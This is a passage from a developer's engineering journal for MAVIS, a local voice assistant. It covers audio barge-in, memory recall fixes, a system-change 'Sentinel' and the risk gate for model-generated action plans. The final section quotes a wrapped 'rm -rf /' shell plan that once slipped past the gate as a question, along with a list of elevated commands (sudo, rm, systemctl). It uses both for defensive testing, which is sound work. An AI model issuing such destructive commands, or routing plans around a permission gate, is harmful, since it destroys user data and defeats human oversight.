2. Addressing MAVIS left a comma behind: "MAVIS, open Firefox browser" became ", open firefox browser", and no prefix matched.
3. `find_app` required every spoken word to appear in the app's name, so "firefox browser" didn't match Firefox.
**Fix:** The verb may appear anywhere, *provided what follows names something real* — a URL or an installed app. That evidence is what keeps "how do I open a file" out. Punctuation is trimmed at both ends after the wake word. `find_app` gained a last rule: an app whose name appears in what was said, longest match first, so "visual studio code" beats "code".
**And the deeper one:** nothing told the model it can't act. Rule 14 now says so plainly — it cannot open apps or control the machine, and should say so rather than narrate. The planner's own "Opening Firefox." is unaffected: that is only spoken when the app actually launches.

### Problem · The model repeated its own last reply
**Symptom:** Three times, a short or garbled utterance was answered with the previous reply word for word — including reading the clipboard out unprompted, and "Your name is Mavis" with "The user's name is Manav." sitting sixteen lines above it in the same prompt.
**Cause:** Fifteen events of history — about seven exchanges — and the facts placed far from the question. A 3.8B model copies the nearest plausible answer.
**Fix:** History cut to the last three exchanges. The profile facts moved to the *end* of the system prompt, under a heading that says they are current and outrank the conversation (rules 15 and 16 say the same in words).

### Decision · Say "I didn't catch that" instead of answering a guess
**Why:** "I'm working on it right now, where it is" was a misheard question, and MAVIS answered it confidently. The worker already computes each transcript's confidence but was throwing it away.
**Decision:** Confidence travels with the text. Below 0.55 — above the worker's own 0.45 floor, where Whisper returns fluent nonsense — MAVIS says it didn't catch it rather than answering.

### Decision · Barge-in: listen while speaking, stop when spoken to
**Context:** The microphone was muted outright while MAVIS talked, so the interruption machinery built in Phase 5 (kill playback, drain the queue) could never fire from voice: the only path to it was a `UserIntent` that could not be produced. "Always present, never intrusive" fails if you can't stop it talking.
**Decision:** Keep analysing audio during playback, against a threshold raised above MAVIS's own voice. `echo_level` tracks how loud playback arrives in the microphone, rising fast and falling slowly; it takes **1.4×** that to count as someone speaking, confirmed in 150 ms rather than the usual 250. The first 750 ms of a reply is spent measuring the echo and can't be interrupted. On trigger, `stt.rs` publishes `TtsInterrupt` immediately — before transcription, because an interruption that lands two seconds later isn't one — and the rest of the sentence is captured as an ordinary utterance.
**"Stop" itself:** recognised in the planner as a request for silence, not a question, so the model never gets a turn to answer it. Narrow by construction: at most four words, and one of them has to be the point of the sentence.
**Evidence:** Simulated against MAVIS's own voice at four loudness levels: no self-interruption at any of them, and a voice twice as loud as the echo broke through at all four. 1.5× did not, and 2.0× as a ratio failed entirely — smoothing keeps a syllable from ever reaching its full height between gaps. **Not yet tried on real speakers**, where the echo depends on volume and mic placement; `MAVIS_BARGE_IN=0` restores the old behaviour.
**Known limit:** the last fraction of a second of MAVIS's own voice is inside the captured audio. The speech detector and the tail trim remove most of it; headphones remove all of it.

### Problem · Real speech thrown away
- **Four utterances dropped as "too short"** (1.0–1.4 s), including one-word replies. The 1.5 s minimum existed because Whisper invents words from clicks — the worker's speech detector now does that job, so it's down to 0.8 s.
- **One dropped as "it was the room"** when the floor had drifted to 0.22. That test now only drops audio that never reached the *end* threshold; anything above goes to the worker, which is better at this than an energy comparison.
- **The floor drifted because it learned from the wrong frames.** It updated on every frame not yet confirmed as speech, so a word's onset and post-playback echo pushed it up. It now only learns from frames clearly below the speech threshold.

### Decision · A question is not a memory
**Why:** Recall kept feeding the user's own past questions back into the prompt ("[recalled] Earlier, user said: What is my name, Mavis?"). That is noise, and it competes with the answer. Questions now score below the storage threshold. Statements, stated facts and preferences are unaffected.

### Problem · The worker's logs never existed
`setup_logging()` was defined and never called, so every `logger.info` in the Python worker went nowhere — the root logger defaults to WARNING with no handler. Only `print()` reached the Rust log. Every STT diagnostic added on 09-22 was invisible during the 09-26 run: speech found, segments dropped, confidence, all of it. Called now, in `main()`.

### Not a bug · No shutdown lines after Ctrl+C
The log ends at `^C` with none of the shutdown messages. Ctrl+C goes to every process in the foreground group, so `tee` dies first and the rest of the output has nowhere to go. Redirect instead of piping (`> ~/mavis-test.log 2>&1`) to see the shutdown sequence.

### Minor
- Kokoro asked Hugging Face about its weights on every load. When the model is already in the cache, `HF_HUB_OFFLINE` is now set before the import, so a local-first assistant starts without the network. *(Moved to the worker in §35: set from Kokoro, it also stopped other models downloading.)*
- The two `/dev/dsp` ALSA errors are cpal probing the legacy OSS device. Harmless.

### Still open after this run
- **Transcription quality is now the weak link**: "Hello Robus", "I'm in blinding, watch yours". The measured room level was 0.16–0.18 with speech frames peaking at 0.75, which means the input is almost certainly clipping. The mic gain was raised to 0.6 back when thresholds were fixed numbers (§4); they follow the room now, so a lower gain costs nothing and gives Whisper cleaner audio.
- MAVIS captures from `sysdefault:CARD=Generic` rather than PipeWire, bypassing whatever processing is configured there. Changing it needs the `pw-play --device`/`--target` bug fixed first, or playback breaks.

---

## 17. The 2026-09-27 run — MAVIS interrupting itself

Barge-in's first contact with real speakers. Every single reply was cut off one to two seconds in, with `VAD: user spoke during playback — interrupting MAVIS` while nobody was speaking. From the user: "it does respond, but gets cut off after 2 words, no audio."

### Problem · The measuring window was spent on silence
**Symptom:** Six replies, six self-interruptions. The thresholds in the log give it away: `SPEECH START (level=0.4822, threshold=0.2900, noise_floor=0.1611)` — 0.2900 is exactly 1.8× the noise floor, the *room* threshold. The echo estimate was contributing nothing.
**Actual cause:** `tts_active` is set when a reply is queued, but the sound doesn't arrive until Kokoro has synthesised it and `pw-play` has started — about a second later. The 750 ms measuring window was spent on that silence, so when MAVIS's first word came out of the speakers it was measured against an echo estimate of zero, and it cleared the room threshold immediately.
**Fix:** The window counts frames of *audible* playback, not wall-clock time. Silence teaches nothing about the echo, so the countdown doesn't run during it.
**Also changed:** the echo estimate is now the loudest MAVIS has recently been heard at, decaying about 14% a second, rather than a moving average. An average sits below the syllable peaks, so every peak looked like someone talking.
**Evidence:** Reproduced in a test that mimics the real sequence — playback announced, 1.5 s of silence, then MAVIS's voice for nine seconds — which fails against the old code and passes now. Across three echo levels there is no self-interruption, and a voice at twice the echo level still breaks through.

### Decision · An interruption is a pause, not a kill
**Context:** The first version killed playback the moment it thought it heard someone. When that judgement is wrong the reply is gone, which is what made the failure above so total — MAVIS was mute for the whole session.
**Decision:** The VAD's interruption now *suspends* playback (SIGSTOP) instead of ending it. The transcript decides what happens next: real speech kills it and answers, while nothing, noise, or an unusable transcript resumes it (SIGCONT) from the same sample. Every path that abandons an utterance — too short, too quiet, transcription failed — resumes too, or a reply would stay suspended forever.
**Why it matters beyond this bug:** it changes the cost of being wrong. A false interruption is now a pause of a second or two in the middle of a sentence, not a lost answer, which is what makes it safe to keep barge-in on by default at all.
**Note:** killing a suspended player needs SIGCONT first — a stopped process doesn't act on SIGTERM until it runs again.

### Problem · The microphone is clipping
**Symptom:** `peak=1.000` on every single utterance, transcription confidence between 0.37 and 0.75, and several correct-sounding transcripts dropped for low confidence.
**Cause:** input gain. The waveform is hitting the ceiling and being squared off; Whisper degrades badly on that, and no model or threshold change compensates.
**Fix:** none available in code — the worker now says so loudly in the log when it sees a clipped utterance, with the command to fix it. The 0.6 gain this traces back to was my own guess from 2026-09-20 (§4), made when the thresholds were fixed numbers; they follow the room now, so a quieter microphone costs nothing.

### Decision · Prefer PipeWire over the raw sound card for capture
**Context:** Device scoring put `sysdefault:CARD=Generic` above `pipewire`, from a 2026-08-15 session where cpal's `default` resolved to a route with no signal.
**Decision:** `pipewire` first, then `pulse`, then `default`, then the card — and anything whose name mentions echo cancellation above all of them.
**Why:** going straight to the card bypasses everything the audio server does: the source the user actually selected, their input processing, and echo cancellation. Echo cancellation is the real answer to barge-in with speakers — with it the microphone never hears MAVIS at all, and the thresholds above stop mattering. `MAVIS_AUDIO_DEVICE` still overrides by exact name.

### Problem · `MAVIS_AUDIO_DEVICE` broke playback
Long-known (§14), fixed here because it blocks the change above: the variable names a *microphone*, and the executor was passing it to the audio player as an output device — with `--device`, which isn't even `pw-play`'s flag for that. Playback output now has its own variable, `MAVIS_AUDIO_OUTPUT`, and each player gets the flag it actually takes.

### What worked in this run
- The speech detector: two utterances of pure noise came back as "0.00s speech in 0 region(s)" and never reached Whisper.
- "Sorry, I didn't catch that" fired correctly on a 0.46-confidence transcript.
- The worker's logs appeared for the first time, which is the only reason `peak=1.000` and the VAD-filter timings were visible at all.
- Replies stayed fast: 0.5–3.9 s, median under a second.
- The name came back right, including from "Mavis, what's my name?" — the phrasing that got it wrong on 09-26.

---

## 18. Memory that follows you into the next session

**Symptom (2026-09-30):** MAVIS had just started. The user said "hello Mavis, can you hear me". MAVIS read out a shell command — the contents of the clipboard, from a session four days earlier.

### Problem · A new run started mid-conversation
**Actual cause:** working memory's event ring is written to disk and restored at startup, so the prompt for the very first utterance of a fresh run ended with:

```
- [user] What is on my clipboard, Mavis?
- [mavis] MAVIS_SENTINEL=1 … cargo run 2>&1 | tee ~/mavis-test.log
- [user] What is on my clipboard, Mavis?
- [mavis] MAVIS_SENTINEL=1 … cargo run 2>&1 | tee ~/mavis-test.log
```

A small model asked a vague question after that pattern answers with the pattern. This is §16's echo problem again, except the history it copied from was days old and nothing in the session could explain it.

**Fix:** a restart starts a new conversation. The event ring, the current intent and the active plan are dropped at startup; the user's name stays, and so do recall, the daily summaries and the entity graph, which are the things worth keeping. What MAVIS knows survives a restart. What was being said doesn't.

**Reverses:** part of Phase 5's "session recovery" (2026-08-26), which restored the conversation so MAVIS could carry on after a crash. In practice restarts are far more often deliberate than crashes, and resuming a four-day-old thread is worse than starting clean.

### Problem · Recall kept returning the question being asked
**Symptom:** "Mavis, can you hear me?" recalled "Hello Robus, can you hear me?" and the hallucinated greeting from the 09-22 run.
**Two causes:**
1. Questions were stored as memories until 09-26. They aren't any more, but everything recorded before that is still in the database. `purge_by_current_rules()` now deletes, at startup, anything today's rules would not store — idempotent, and it reports how many went.
2. Full-text search matched on the words that matter least. A recalled memory that is essentially the sentence being answered — 70% word overlap or more, measured both ways — is now dropped before it reaches the prompt.

**Evidence:** With an old-style database seeded with two stored questions and two statements: the questions are purged, "Mavis, can you hear me?" now recalls nothing at all, "what am I working on" recalls the sentinel statement, and "what is my name" recalls the name. Tested directly against the store.

### Problem · "What's on my clipboard?" — "main" (2026-09-30, later run)
**Symptom:** Three clipboard questions, three replies of `"main"`.
**Actual cause:** The clipboard held 3,158 characters of copied terminal session. It was injected raw, newlines and all, so everything after the first line became its own line in Working Memory — shell prompts, `git reset --soft HEAD~1`, the lot — and the model answered with a word lifted from a shell prompt.
**Fix:** the clipboard is flattened to a single line before injection, and when it's longer than 200 characters MAVIS says how long it is rather than pretending the fragment is the whole thing.

### Decision · Recall surfaces facts, not conversation
**Why:** Even after questions stopped being stored, recall kept returning ordinary chatter: answering a clipboard question, it offered "Earlier, user said: MAVIS, open Firefox browser." A command from last week is not context for anything.
**Decision:** only memories scoring 8 or more — the band `score_importance` already reserves for something the user stated about themselves — are injected into prompts. Everything is still recorded; replay and the daily summaries read all of it.
**Evidence:** against a seeded store, "What is on my clipboard, MAVIS?" now recalls nothing, while "what am I working on", "what is my name" and "what compositor" each recall the matching stated fact.

### Decision · Scale audio that arrives above full scale
**Context:** every utterance for three runs has arrived at 2.2–2.3× full scale. Whisper and Silero both expect samples within [-1, 1].
**Decision:** the worker scales anything above 1.0 down to 0.95 before the speech detector sees it, and says so with the real figure.
**Why this can help rather than just tidy up:** a signal that *saturates* is capped at 1.0 and the waveform is destroyed. A peak of 2.2 means gain was applied after capture — nothing is clipped at the ceiling, it is simply too loud — and scaling that back is exact. Where the microphone preamp itself distorted first, scaling still prevents the extra damage of feeding out-of-range samples into the mel filterbank.
**Still the right fix:** turn the capture gain down. This is a guard, not a cure.

### Still open · The microphone
`peak=2.259` in this run — the signal is not merely clipping, it is arriving at more than double full scale, so PipeWire is applying gain above 100%. The warning now prints the real figure instead of "1.0". Everything else on the audio path is downstream of this: at that level Whisper returned "Hello, Moogers" for "hello Mavis" and a 0.37 confidence.

## 19. The Sentinel speaks — Phase 8.5 step 2b

**Date:** 2026-10-01. **Status:** built, `cargo test` and `cargo clippy` clean. **Not yet heard on hardware** — every claim below is about tests against seeded stores and the event bus, not a voice run.

What it does, with `MAVIS_SENTINEL=1`:

- **Leads.** On the next utterance, pending Notable (and, from step 3, Critical) changes are said first — the same one-sentence-per-update summary as step 2a — and then the utterance is handled as normal. Each change is marked announced so it is told once.
- **"What changed recently?"** — answered from the store: every severity, the latest three updates at most, a week by default or the window the planner already recognises ("yesterday", "this morning", "last week").
- **"What did that update do?"** — the update MAVIS last spoke about, or the most recent one if it hasn't spoken about any.

With the Sentinel off, nothing here runs: the planner doesn't open `sentinel.db` and these questions go to the model exactly as before.

### Decision · No LLM on this path, not even to phrase it
**Why:** three reasons, any one sufficient. Worker replies are cut to two sentences and 180 characters, so a package list would be truncated. The 3.8B model is unreliable at keeping a list of names intact. And a model "summarising" what changed is a model choosing which packages are worth mentioning — a severity decision by another name, which ADR-007 and ADR-010 rule out. The sentences come from the store; the questions are recognised by phrase, like the action intents (ADR-006), and never reach the worker.
**Evidence:** **Proven.** A planner-level test sends "MAVIS, what changed recently?" through `handle_event` and asserts no `WorkerRequest` is published; with the Sentinel wiring removed it fails.

### Decision · The lead is its own plan, published before the reply
**Why:** the permission gate reviews plans in order and the TTS queue plays in order, so a `say` published first is spoken first — and it fills the second or two the model takes to answer instead of adding to the wait. It also lands in the working-memory ring as something MAVIS said, so a follow-up about "hyprland" has context.
**Not a lead:** "stop" — a request for silence is never answered with news. A question about changes — the answer covers it, so there is no separate lead.
**Evidence:** **Proven** at the bus: "open firefox" with one pending change publishes the announcement and then the app plan, in that order; the same utterance again publishes only the app plan. Fails without the wiring. Whether it *sounds* right — order, pacing, barge-in over it — is untested until a hardware run.

### Decision · Marked told before it is spoken, and not spoken if that fails
**Why:** if marking failed and the announcement were spoken anyway, it would be repeated on every utterance until the database recovered — the most intrusive failure available. Silence plus a warning in the log is better.
**Consequence:** "told" means "published to the queue", not "heard". If the user talks over it, it isn't repeated — it is still answerable by asking what changed.

### Decision · A backlog is counted, not read
**Context:** a machine left off for a fortnight might have five updates' worth of pending changes.
**Decision:** the newest two updates are spoken; the rest are counted ("There were also 3 earlier updates. Ask me what changed to hear about them.") and **all** are marked told.
**Rejected:** marking only the spoken ones. The rest would then lead the next utterance, and the one after — the same news dripped out two at a time.
**Known gap:** "what changed?" defaults to the last week, so a counted update older than that needs "what changed last week" or it won't come back. Acceptable for now; noted rather than engineered around.

### Decision · "That update" is the one last mentioned, not the newest
**Why:** routine updates are never announced, so the common case is: Friday's update pulled in hyprland, Saturday's only upgraded things, MAVIS mentions Friday's on Monday, and the user asks "what did that update do?". The newest is Saturday's — the wrong answer. The planner keeps the start of the last update it spoke about; it is lost on a planner restart, which only means the question falls back to the newest.
**Evidence:** **Proven** against a seeded store with exactly that shape.

### Decision · Long lists give a count and five names
**Why:** 2b is the first time these sentences are spoken, and "didn't ask for" includes every dependency of something the user *did* ask for — `pacman -S plasma` pulls in well over a hundred packages. Past five names a sentence now says "pulled in 140 packages you didn't ask for, including a, b, c, d and e". Upgrades are counted past two when describing an update. The full lists stay in the store.
**Evidence:** **Proven** — a 40-package test sentence names five; at the cap all names are said.

### Problem · The first-run import was visible as news
**Found:** while wiring the planner, before it shipped. Not by a user.
**Cause:** the first run recorded history and *then* marked it announced, as two steps. With nothing but the Sentinel reading the store that didn't matter. Once the planner asks for pending changes on every utterance, it does: the first run lands 20 s after startup — when the user is likely to be talking — and on the target machine is thousands of rows, each its own fsync in autocommit mode, so the gap was seconds long. A read in it would have seen the machine's entire history as unannounced, and the lead would have marked it all told while announcing a sample: "Your system update on 3 March pulled in… There were also 2,077 earlier updates."
**Fix:** `record_all_announced` writes the rows already marked, in one transaction. Batch writes in general are now one transaction, so the planner can't see half an update either.
**Evidence:** **Proven.** A test runs a 3,000-row first-run import on one connection while a second polls for pending changes. Against the old two-step import the poller saw **2,990** pending (failed 4 of 4 runs); with the fix it never sees one. It can't be flaky in the passing direction — inside one transaction there is no instant at which a pending row exists.

### Problem · Every routine upgrade was loaded on every utterance
**Cause:** `unannounced()` selected every row with `announced = 0` and filtered severity in Rust. Routine changes are never announced, so they accumulate there forever — harmless while nothing called it, a growing scan per utterance once the planner did.
**Fix:** the severity filter is in SQL, with an `(announced, severity)` index.
**Evidence:** reasoned, plus tests that every threshold still filters correctly. Not timed.

### Decision · The planner has its own connection to `sentinel.db`
**Why:** the Sentinel owns its store on its own task; sharing it would tie the planner's turn to the Sentinel's scan. SQLite coordinates two connections (rusqlite's default busy timeout is 5 s), and every planner query runs in `spawn_blocking` (rule 8). The Sentinel still only ever updates the `announced` flag, and now so does the planner — the change log stays append-only.

### Still open
- **Hardware.** Hearing the lead before a reply, barge-in over it, and the questions recognised through the real microphone — given the capture-gain problem, "what changed" may well transcribe as something else.
- **Recognition is a positive grammar** in `sentinel/speech.rs`. "What changed in the Rust release?" goes to the model because "rust" isn't in it. Utterances that fall just outside will go to the model, which may invent an answer; widen the grammar from what real runs show, not speculatively.
- `sentinel/speech.rs` is ~940 lines, about 60% tests. `planner.rs` grew by ~70 lines of code.

## 20. Privilege surfaces — Phase 8.5 step 3

**Date:** 2026-10-01. **Status:** built, `cargo test` and `cargo clippy` clean. **Not yet run on hardware**, and step 2b — which speaks these — hasn't been either.

### Decision · Snapshots, not logs
**Why:** packages have a transaction log; these surfaces don't. Each is read into a snapshot (item → detail), diffed against the one stored in `sentinel.db`, and replaced in the same transaction that records the changes. The first read of each surface is a silent baseline, as with package history. An unchanged snapshot writes nothing, so the steady state is reads only.

### Decision · What is watched, and how loud
| Surface | Read from | Critical | Notable | Routine |
|---|---|---|---|---|
| Users | `/etc/passwd` | new account with UID 0; UID changed to 0 | new login account (UID ≥ `UID_MIN`, real shell) | system accounts, removals |
| Groups | `/etc/group` | joining root, wheel, sudo, admin or docker | joining any other group | new groups, leaving |
| SSH keys | `~/.ssh/authorized_keys`, `authorized_keys2` | new key | — | removed key |
| sudoers | `/etc/sudoers`, `/etc/sudoers.d` | any change | — | — |
| systemd | `*.wants` / `*.requires` in `/etc/systemd/system`, `/etc/systemd/user`, `~/.config/systemd/user` | — | newly enabled unit | disabled unit |
| setuid/setgid | `/usr/bin`, `/usr/sbin`, `/usr/lib`, `/usr/libexec`, `/usr/local`, `/opt` | new binary | — | removed |

**Rule:** gaining access is Critical or Notable; losing it is Routine. Static, like every other severity (ADR-007).
**Enabled units are Notable, not Critical:** the PHASES table didn't list them as Critical, and enabling a service is ordinary administration. Spoken once is enough.
**The privileged groups are a fixed list of five.** Which groups actually grant sudo is in sudoers, which MAVIS can't read; these are the conventional ones, plus docker, whose members are root in all but name. Not a growing word list — a short statement of convention.

### Decision · sudoers through metadata only
`/etc/sudoers` is `0440 root`. MAVIS sees size, mtime and inode of each file — of the directory itself where it can't be listed, as on Arch — and reports that the sudo configuration changed, never what it says.

### Decision · The setuid walk runs hourly and after package changes
**Measured** in the sandbox: 123,304 files, 2.6 s cold and 0.6 s warm. Too much every minute. It runs at the first scan, whenever the package log moves (packages are how most binaries arrive), and at least hourly, in `spawn_blocking`. Symlinks are never followed. A binary dropped outside a package is caught within the hour.
**Evidence:** on this sandbox's real filesystem the walk found the same 17 setuid/setgid binaries as an independent Python walk, and two consecutive reads of every surface diffed to nothing.

### Problem · An unreadable surface would have caused a flood
**Found:** while writing the collectors, before anything shipped.
**Cause:** the obvious collector returns an empty snapshot when a file can't be read. Diffed against the last one, that is "every group removed" (Routine, silent), and the next good read is "every member added" — `manav` joining wheel, Critical, notified.
**Fix:** an unreadable surface is left out of the scan entirely; its stored snapshot stays as it was. A missing `authorized_keys` is different — it means no keys, and is read as such.
**Evidence:** **Proven.** Two tests — one on the collector, one through the Sentinel's scan with `/etc/group` moved away and back. Against an empty-on-failure collector both fail; with the fix both pass.

### Decision · Spoken as a sentence per scan, by file name
"Today, eve was added to the wheel group." "Today, a new program that runs as root appeared: helper." Paths are reduced to the file name in speech — a spoken path is all slashes — and kept in full in the store. Routine changes are never volunteered but are described when asked ("what changed?"), which now says "changes", not "updates", since a new SSH key isn't one.

### Decision · Unix only
The module is `#[cfg(unix)]`. Windows and macOS surfaces are step 5.

### Still open
- **Hardware.** A real `usermod -aG`, `systemctl enable`, a key added to `authorized_keys`, and seeing the notification and hearing the sentence.
- **Only the running user's `authorized_keys`.** Root's and other users' aren't readable without root.
- **No package attribution.** A setuid binary that arrived with a package is reported the same as one dropped by hand. Correlating with the package log would make it quieter and more useful; not done.
- **`/etc/passwd` only** — LDAP, SSSD and systemd-homed accounts aren't seen.

## 21. Integrity and advisories — Phase 8.5 step 4

**Date:** 2026-10-06. **Status:** built, `cargo test` and `cargo clippy` clean. Run end to end in the sandbox against the **real tools** — see Evidence. **Not yet run on the target machine.**

### Decision · Each check is a tool's output, snapshotted and diffed
**Why:** same shape as step 3. A check runs a tool, its findings become a snapshot, and the snapshot is diffed against the last one in `sentinel.db`. The first run is a silent baseline — a real machine has plenty of standing mismatches (edited configs, files re-owned by install scripts) and they are history, not news.

| Check | Tool | Runs |
|---|---|---|
| Integrity | `pacman -Qkk`, `rpm -Va`, `dpkg --verify` | daily |
| Advisories | `arch-audit`, `debsecan` (Debian only) | daily, only with `MAVIS_SENTINEL_ADVISORIES=1` |

A check whose tool isn't installed is switched off with one log line.

### Decision · What a finding is worth
| Finding | Severity |
|---|---|
| Content of a packaged file differs (size, checksum, type, link target) | **Critical** |
| A packaged file is missing; its owner or permissions differ | Notable |
| Only its timestamp differs | Routine |
| Any of the above on a config file | Routine |
| A file matches its package again | Routine |
| New advisory the scanner rates high or critical | Notable |
| New advisory rated lower; an advisory that no longer applies | Routine |

**Why config files are Routine:** editing `/etc` is what `/etc` is for. pacman marks them `backup file:`, rpm and dpkg with a `c`.
**Why advisories are never Critical:** an Arch machine carries dozens at any time, many unfixed for months. A desktop notification per advisory would be ignored within a week.
**The scanner's rating is mapped, not judged.** "High" and "Critical" are arch-audit's words (and "high urgency" debsecan's); a fixed rule turns them into Notable. MAVIS says "arch-audit reported…" and nothing about what it means (ADR-010).

### Decision · `dpkg --verify`, not `debsums`
**Departs from PHASES as written.** `debsums` is a separate package most machines don't have; `dpkg --verify` ships with dpkg, checks the same md5sums, and prints the same format as `rpm -Va`, so one parser covers both. Confirmed on dpkg 1.22.6.

### Decision · `debsecan` for the Debian tracker, and only on Debian
`debsecan` is the tracker's own client. Reading the tracker directly means an HTTP client and a very large JSON file (rule 9). It is not run on Ubuntu: it would compare Ubuntu's versions against Debian's and report advisories that don't apply.

### Decision · Advisories need a second opt-in
**Why:** every other Sentinel source reads local files. These two download a list. Nothing about the machine is sent, but a background network request is a different kind of thing from reading a log, and "local-first" means the user decides. `MAVIS_SENTINEL_ADVISORIES=1`, default off.

### Decision · Daily, remembered across restarts, lowest priority
**Measured:** `dpkg --verify` over this sandbox's packaged files took **85 s**. A full verify reads every packaged file, so it runs once a day, under `nice -n 19`, with a 15-minute limit, and the store remembers when it last ran — restarting MAVIS ten times in an afternoon doesn't mean ten disk scans. `MAVIS_SENTINEL_CHECK_NOW=1` runs the daily checks at startup regardless, for testing. Tools run with `LC_ALL=C`: pacman translates its messages, and the parser matches English.
**Cost:** the Sentinel's one-minute scans wait while a check runs. Quick scans are published first, so nothing already found is delayed.

### Problem · A failed tool would have looked like a clean machine
**Found:** while writing the runner. Same class as §20's flood.
**Cause:** a tool that crashes, times out, or can't reach its data prints nothing. Read as an empty result, that is "every finding resolved" — and the next good run reports all of them as new, Critical ones included.
**Fix:** a check returns a result only when the run demonstrably finished: `pacman -Qkk` must print a per-package summary line, `rpm -Va` must not print `error:`, `dpkg --verify`, `arch-audit` and `debsecan` must exit 0. Anything else is "no result" — the stored snapshot stays, and the check is retried in an hour.
**Evidence:** **Proven.** With "no result" read as empty, `a_failed_check_does_not_cause_a_flood` fails. Also seen with the real arch-audit: with its source unreachable it exited 1 and the stored advisory stayed.

### Problem · A verify during an upgrade sees half-installed files
**Found:** by reasoning about Critical false alarms, before anything shipped.
**Cause:** mid-transaction, new files are on disk while the package database still describes the old ones. Every one is a content mismatch — Critical.
**Fix:** the integrity check doesn't start while pacman's `db.lck` exists, and its result is discarded if the lock appeared or the package log moved while it ran. It then stays due and retries next minute.
**Evidence:** **Proven** for the lock — the test fails with the discard removed. **Reasoned** for dpkg and rpm, which have no lock file that shows whether it's held; they rely on the log moving, and a single package that takes minutes to unpack without writing a log line could slip through.

### Problem · Without root, "Permission denied" is not a finding
`pacman -Qkk` as a normal user prints `(Permission denied)` for every file it can't stat. Those lines are skipped; rpm's `?` flags and `(Permission denied)` suffix likewise. **Seen** in real pacman output as an unprivileged user. It means root-only files are simply not checked — a limit, not an alarm.

### Evidence · The real tools, end to end
**Date:** 2026-10-06, in the sandbox (Ubuntu 24.04; no Arch machine).
- **pacman 6.0.2** — a package crafted into a real local database, then altered. `pacman -Qkk` output captured as root and as an unprivileged user; the fixture in `integrity.rs` is that output.
- **rpm 4.18.2** — a real RPM built, installed and altered; `rpm -Va` output is the fixture.
- **dpkg 1.22.6** — `dpkg --verify` against this system, with `/usr/bin/debsums` edited.
- **arch-audit 0.1.20** — built from source and run against a crafted advisory list; the `--format` output is the fixture.
- **debsecan 0.4.20.1** — run against a crafted data file; its output is the fixture.

Then the whole path — runner, parser, store, diff, sentence — with the real binaries:
```
pacman + arch-audit   baseline: 0 changes
  after altering      [critical] /opt/mavis-test/bin/hello (from testpkg) no longer matches…
                      [routine]  …/etc/hello.conf (config)
                      [notable]  …/libhello is missing
                      [notable]  arch-audit reports testpkg is affected by CVE-2024-0001, rated critical
  third run           0 changes
dpkg                  baseline: 0 changes (9,395 standing findings — a container image without docs)
  after altering      [critical] /usr/bin/debsums no longer matches what its package installed
  after restoring     [routine]  /usr/bin/debsums matches its package again
```
What this does **not** show: a real Arch system's standing noise, how long `pacman -Qkk` takes on the target disk, or arch-audit against the live advisory feed.

### Still open
- **Hardware.** None of it has run on the target machine.
- **Install scripts.** A new package whose scriptlet re-owns its own files will be reported once as "permissions changed on a packaged file". True, and probably unwanted.
- **Root-only files aren't verified** without root.
- **rpm and dpkg name no package** in a finding; only pacman's output carries it.
- **No advisories on Fedora or Ubuntu.** PHASES names only arch-audit and the Debian tracker.

---

## 22. Windows and macOS — Phase 8.5 step 5

**Date:** 2026-10-06. **Status:** **UNVERIFIED ON REAL HARDWARE**, like the RPM log parser before it. Compiles and is linted on Linux; parsers tested against samples written by hand in the shape the commands are documented to print. Nothing here has run on Windows or macOS, and MAVIS itself has not either.

### What it watches
| | Source | How | Loud when |
|---|---|---|---|
| Windows | Store apps and installed programs | `Get-AppxPackage` + the three Uninstall registry keys | an app appears (Notable) |
| | Scheduled tasks, startup items | `Get-ScheduledTask`, `Win32_StartupCommand` | one is added (Notable) |
| | Defender | `Get-MpThreatDetection` + `Get-MpThreat` | a new detection (Critical) |
| macOS | Homebrew | `brew list --versions` | a formula or cask appears (Notable) |
| | Installer packages | `pkgutil --pkgs`, without `com.apple.*` | a package appears (Notable) |
| | launchd | `*.plist` in `/Library/LaunchDaemons`, `/Library/LaunchAgents`, `~/Library/LaunchAgents` | a job is added (Notable) |

Hourly. Same snapshot-and-diff as steps 3 and 4, so the first run is a silent baseline.

### Decision · An app that comes back is said to have come back
**Context:** PHASES calls out Windows restoring removed apps on update. That is the Hyprland case on another platform.
**Decision:** when an app appears and the store already holds its removal, the change is marked `returned` and spoken as "<app> is back after being removed" rather than "was installed".
**Evidence:** **Proven** at the Sentinel level with a fed inventory: baseline, removal, reappearance.

### Decision · PowerShell prints an end marker
Every script ends by printing `MAVIS-END`. Output without it was cut short and is discarded — the flood guard of §20 and §21 again, for a tool whose exit status says little.

### Decision · A Defender detection is Critical and reported as Defender's
"Microsoft Defender reported a detection: Trojan:Win32/…". The name is Defender's; MAVIS adds nothing (ADR-010). Entries ageing out of Defender's history are not changes.

### Not built · winget
`winget list` shows exactly the two lists already read — Store packages and the Uninstall registry — as a width-truncated table that can't be parsed reliably. Running it would add nothing but a fragile parser.

### Not built · XProtect
**Departs from PHASES as written.** XProtect has no command that lists detections; they are only in the unified log, in a format I could not confirm from here. A scanner verdict is the one thing in this subsystem that must not be guessed at: a wrong parse either invents a detection or hides one. Left unbuilt rather than written blind.

### Still open
- **Everything, on real hardware.** Cmdlet properties, PowerShell's output encoding, how noisy Windows' own scheduled tasks are after a feature update.
- **One line is not even compiled:** the `#[cfg(windows)]` call that stops a console window flashing. The method exists in tokio 1.53; the build has never run on Windows.
- **No "did you ask for it"** on either platform — every new app is Notable, including ones just installed on purpose.

## 23. Finishing Phase 8

**Date:** 2026-10-07. **Status:** built, `cargo test` (203 → 233 tests), `cargo clippy` and `ruff` clean. **Nothing here can be reached by voice yet**: the planner only produces actions that score 0–2, so the gate never asks. Everything below is proven on the event bus, with the real gate, executor and files — not heard.

### Problem · A wrapped plan turned a refusal into a question
**Found:** reading the gate next to the executor. Not in §8.4; new.
**Cause:** the executor accepts three plan shapes — an array, a bare action, and `{"actions": [...]}`. The gate knew only the first two. A wrapped plan was scored as one action of unknown type: 5, "Shall I?".
**Why it mattered:** `{"actions":[{"type":"shell","command":"rm -rf /"}]}` should be refused outright. It was asked about instead, and a plain "yes" would have run it. Administrator-level commands likewise needed only "yes".
**Fix:** one function, `risk::actions`, reads a plan. The gate scores what it returns and the executor runs what it returns.
**Evidence:** **Proven.** On the old code the wrapped `rm -rf /` scored `5 Confirm`; now `Deny` in all three shapes.

### Problem · A command launched as an "app" scored 2 (§8.4)
**Cause:** `ELEVATED_TOKENS` carry a trailing space, so a target of exactly `sudo` never matched, and `args` were not looked at.
**Fix:** an `app` whose program is one the shell rules name (`sudo`, `rm`, `systemctl`…), or which is handed code to run (`-c`, `-e`), is scored as the command line it amounts to. Program names are matched whole — `shutdown-timer` is an application — and a URL is never read as a command, or "play shutdown on YouTube" would have been refused.
